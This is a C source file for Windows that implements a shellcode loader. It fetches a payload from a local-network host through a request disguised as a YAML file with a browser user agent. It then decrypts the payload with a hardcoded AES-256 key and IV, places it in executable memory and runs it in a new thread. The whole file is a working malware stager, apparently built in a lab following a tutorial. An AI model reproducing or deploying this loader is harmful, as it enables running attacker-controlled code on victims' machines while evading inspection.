#include <windows.h>
#include <winhttp.h>
#include <stdio.h>
#include <stdlib.h>
#include <string.h>
#include <wincrypt.h>

#pragma comment(lib, "winhttp.lib")
#pragma comment(lib, "advapi32.lib")

// structure to hold downloaded data
typedef struct {
    LPSTR data;
    DWORD size;
} Buffer;

// function declarations
Buffer winreq(LPCWSTR domain, LPCWSTR path);
BOOL shellcodefromurl(PBYTE* pPayloadBytes, SIZE_T* sPayloadSize);
BOOL decrypt_aes(PBYTE encryptedData, DWORD encryptedSize, PBYTE* decryptedData, DWORD* decryptedSize);

int main() {

    PBYTE pPayloadBytes = NULL;
    SIZE_T sPayloadSize = 0;

    // download shellcode from url
    if (shellcodefromurl(&pPayloadBytes, &sPayloadSize) == FALSE) {
        printf("failed to download payload\n");
        return 1;
    }

    printf("downloaded %zu bytes\n", sPayloadSize);

    // print first few bytes to check what we got
    printf("first 16 bytes: ");
    for (int i = 0; i < 16 && i < sPayloadSize; i++) {
        printf("%02x ", pPayloadBytes[i]);
    }
    printf("\n");
    
    // declare variables outside the if/else blocks
    PBYTE decryptedData = NULL;
    DWORD decryptedSize = 0;
    
    // check if it's already shellcode (not encrypted)
    unsigned char first = pPayloadBytes[0];
    if (first == 0xfc || first == 0x48 || first == 0x4d || first == 0x50) {
        printf("data appears to be plain shellcode, not encrypted\n");
        printf("using downloaded data directly\n");
        
        // use the downloaded data directly
        decryptedData = pPayloadBytes;
        decryptedSize = (DWORD)sPayloadSize;
        
        // don't free pPayloadBytes since we're using it directly
        pPayloadBytes = NULL;
        
        printf("shellcode size: %d bytes\n", decryptedSize);
        printf("looks like valid shellcode\n");
    } else {
        printf("data appears to be encrypted, attempting decryption...\n");
        
        printf("decrypting shellcode...\n");
        if (decrypt_aes(pPayloadBytes, (DWORD)sPayloadSize, &decryptedData, &decryptedSize) == FALSE) {
            printf("failed to decrypt shellcode\n");
            free(pPayloadBytes);
            printf("press any key to exit...\n");
            getchar();
            return 1;
        }
        
        printf("decrypted %d bytes\n", decryptedSize);
        
        // print first few bytes of decrypted shellcode
        printf("first 16 bytes (decrypted): ");
        for (int i = 0; i < 16 && i < (int)decryptedSize; i++) {
            printf("%02x ", decryptedData[i]);
        }
        printf("\n");
        
        // check if it looks like shellcode
        if (decryptedSize > 0) {
            unsigned char first = decryptedData[0];
            if (first == 0xfc || first == 0x48 || first == 0x4d || first == 0x50) {
                printf("looks like valid shellcode\n");
            }
            else {
                printf("warning: doesn't look like shellcode (starts with 0x%02x)\n", first);
                free(pPayloadBytes);
                free(decryptedData);
                printf("press any key to exit...\n");
                getchar();
                return 1;
            }
        }
        
        // free the original downloaded data since we're using decrypted data
        free(pPayloadBytes);
        pPayloadBytes = NULL;
    }

    // allocate executable memory
    void* exec = VirtualAlloc(0, decryptedSize, MEM_COMMIT, PAGE_EXECUTE_READWRITE);
    if (!exec) {
        printf("failed to allocate executable memory\n");
        free(pPayloadBytes);
        free(decryptedData);
        return 1;
    }

    printf("allocated executable memory at: 0x%p\n", exec);

    // copy shellcode to executable memory
    memcpy(exec, decryptedData, decryptedSize);
    printf("copied shellcode to executable memory\n");

    // execute shellcode using CreateThread (like the tutorial)
    printf("executing shellcode...\n");

    // add exception handling
    __try {
        HANDLE hThread = CreateThread(NULL, 0, (LPTHREAD_START_ROUTINE)exec, NULL, 0, NULL);
        if (hThread == NULL) {
            printf("failed to create thread: %d\n", GetLastError());
            free(pPayloadBytes);
            free(decryptedData);
            return 1;
        }

        printf("shellcode thread created, waiting for completion...\n");
        WaitForSingleObject(hThread, INFINITE);

        printf("shellcode thread completed\n");
    }
    __except (EXCEPTION_EXECUTE_HANDLER) {
        printf("exception occurred during shellcode execution: 0x%x\n", GetExceptionCode());
        free(pPayloadBytes);
        free(decryptedData);
        return 1;
    }

    // cleanup
    free(pPayloadBytes);
    free(decryptedData);
    
    // pause to see output
    printf("press any key to exit...\n");
    getchar();
    
    return 0;
}

Buffer winreq(LPCWSTR domain, LPCWSTR path) {

    BOOL  bResults = FALSE;
    DWORD dwSize = 0;
    LPBYTE pszOutBuffer = NULL, pszNewBuffer = NULL;
    DWORD dwDownloaded = 0, dwTotal = 0;
    LPCWSTR accept[2] = { L"application/octet-stream", NULL };

    HINTERNET hSession = NULL,
        hConnect = NULL,
        hRequest = NULL;

    // use winhttpopen to obtain a session handle
    hSession = WinHttpOpen(L"mozilla/5.0 (windows nt 10.0; win64; x64) applewebkit/537.36",
        WINHTTP_ACCESS_TYPE_DEFAULT_PROXY,
        WINHTTP_NO_PROXY_NAME,
        WINHTTP_NO_PROXY_BYPASS, 0);
    if (!hSession) {
        printf("failed in winhttpopen (%u)\n", GetLastError());
        goto finished;
    }
    printf("success in winhttpopen\n");

    // specify an http server
    hConnect = WinHttpConnect(hSession, domain, INTERNET_DEFAULT_HTTP_PORT, 0);
    if (!hConnect) {
        printf("failed in winhttpconnect (%u)\n", GetLastError());
        goto finished;
    }

    // create an http request handle
    hRequest = WinHttpOpenRequest(hConnect, L"GET", path, NULL, WINHTTP_NO_REFERER, accept, NULL);
    if (!hRequest) {
        printf("failed in winhttpopenrequest (%u)\n", GetLastError());
        goto finished;
    }
    printf("success in winhttpopenrequest\n");

    // send a request
    bResults = WinHttpSendRequest(hRequest, WINHTTP_NO_ADDITIONAL_HEADERS, 0, WINHTTP_NO_REQUEST_DATA, 0, 0, 0);
    if (!bResults) {
        printf("failed in winhttpsendrequest (%u)\n", GetLastError());
        goto finished;
    }
    printf("success in winhttpsendrequest\n");

    // end the request
    bResults = WinHttpReceiveResponse(hRequest, NULL);
    if (!bResults) {
        printf("failed in winhttpreceiveresponse (%u)\n", GetLastError());
        goto finished;
    }
    printf("success in winhttpreceiveresponse\n");

    // keep checking for data until there is nothing left
    do {
        // check for available data
        bResults = WinHttpQueryDataAvailable(hRequest, &dwSize);
        if (!bResults) {
            printf("error in winhttpquerydataavailable (%u)\n", GetLastError());
            break;
        }

        // allocate space for the buffer
        pszNewBuffer = (LPBYTE)realloc(pszOutBuffer, dwTotal + dwSize);
        if (!pszNewBuffer) {
            printf("out of memory\n");
            bResults = FALSE;
            break;
        }
        pszOutBuffer = pszNewBuffer;

        // read the data
        bResults = WinHttpReadData(hRequest, pszOutBuffer + dwTotal, dwSize, &dwDownloaded);
        if (!bResults) {
            printf("error in winhttpreaddata (%u)\n", GetLastError());
            break;
        }

        dwTotal += dwDownloaded;
        printf("downloaded %u bytes...\n", dwTotal);
    } while (dwDownloaded != 0);

finished:

    // close any open handles
    if (hRequest) WinHttpCloseHandle(hRequest);
    if (hConnect) WinHttpCloseHandle(hConnect);
    if (hSession) WinHttpCloseHandle(hSession);

    if (!bResults) {
        printf("failed retrieving the shellcode\n");
        free(pszOutBuffer);
        pszOutBuffer = NULL;
        dwTotal = 0;
    }
    else {
        printf("success retrieving the shellcode\n");
        printf("shellcode size: %u\n", dwTotal);
    }

    Buffer buffer;
    buffer.data = (LPSTR)pszOutBuffer;
    buffer.size = dwTotal;

    return buffer;
}

BOOL shellcodefromurl(PBYTE* pPayloadBytes, SIZE_T* sPayloadSize) {

    Buffer buffer = winreq(L"192.168.88.133", L"/hello.yml?z=39200");

    if (buffer.data == NULL || buffer.size == 0) {
        return FALSE;
    }

    *pPayloadBytes = (PBYTE)buffer.data;
    *sPayloadSize = buffer.size;

    return TRUE;
}

BOOL decrypt_aes(PBYTE encryptedData, DWORD encryptedSize, PBYTE* decryptedData, DWORD* decryptedSize) {

    HCRYPTPROV hProv = 0;
    HCRYPTKEY hKey = 0;
    BOOL result = FALSE;
    DWORD blockSize = 16; // aes block size
    DWORD numBlocks = 0;
    DWORD dataLen = 0;

    // hardcoded aes key and iv - matching your encryption command
    BYTE key[] = "D(G+KbPeShVmYq3t6v9y$B&E)H@McQfT";
    BYTE iv[] = "8y/B?E(G+KbPeShV";

    // skip the first 16 bytes (iv) and use the rest as ciphertext
    DWORD cipherSize = encryptedSize - 16;
    PBYTE cipherText = encryptedData + 16;

    // acquire crypto context
    if (!CryptAcquireContext(&hProv, NULL, NULL, PROV_RSA_AES, CRYPT_VERIFYCONTEXT)) {
        printf("cryptacquirecontext failed: %d\n", GetLastError());
        return FALSE;
    }

    // create a key blob for aes-256
    struct {
        BLOBHEADER hdr;
        DWORD dwKeySize;
        BYTE rgbKeyData[32];
    } keyBlob;
    
    keyBlob.hdr.bType = PLAINTEXTKEYBLOB;
    keyBlob.hdr.bVersion = CUR_BLOB_VERSION;
    keyBlob.hdr.reserved = 0;
    keyBlob.hdr.aiKeyAlg = CALG_AES_256;
    keyBlob.dwKeySize = 32;
    memcpy(keyBlob.rgbKeyData, key, 32);

    // import the key
    if (!CryptImportKey(hProv, (BYTE*)&keyBlob, sizeof(keyBlob), 0, 0, &hKey)) {
        printf("cryptimportkey failed: %d\n", GetLastError());
        goto cleanup;
    }

    // set iv
    if (!CryptSetKeyParam(hKey, KP_IV, iv, 0)) {
        printf("cryptsetkeyparam failed: %d\n", GetLastError());
        goto cleanup;
    }

    // allocate memory for decrypted data
    *decryptedData = (PBYTE)malloc(cipherSize);
    if (!*decryptedData) {
        printf("memory allocation failed\n");
        goto cleanup;
    }

    memcpy(*decryptedData, cipherText, cipherSize);
    *decryptedSize = cipherSize;

    // decrypt the entire buffer at once
    dataLen = cipherSize;
    if (!CryptDecrypt(hKey, 0, TRUE, 0, *decryptedData, &dataLen)) {
        printf("cryptdecrypt failed: %d\n", GetLastError());
        free(*decryptedData);
        *decryptedData = NULL;
        goto cleanup;
    }
    
    printf("decrypted %d bytes successfully\n", dataLen);

    result = TRUE;

cleanup:
    if (hKey) CryptDestroyKey(hKey);
    if (hProv) CryptReleaseContext(hProv, 0);

    return result;
}
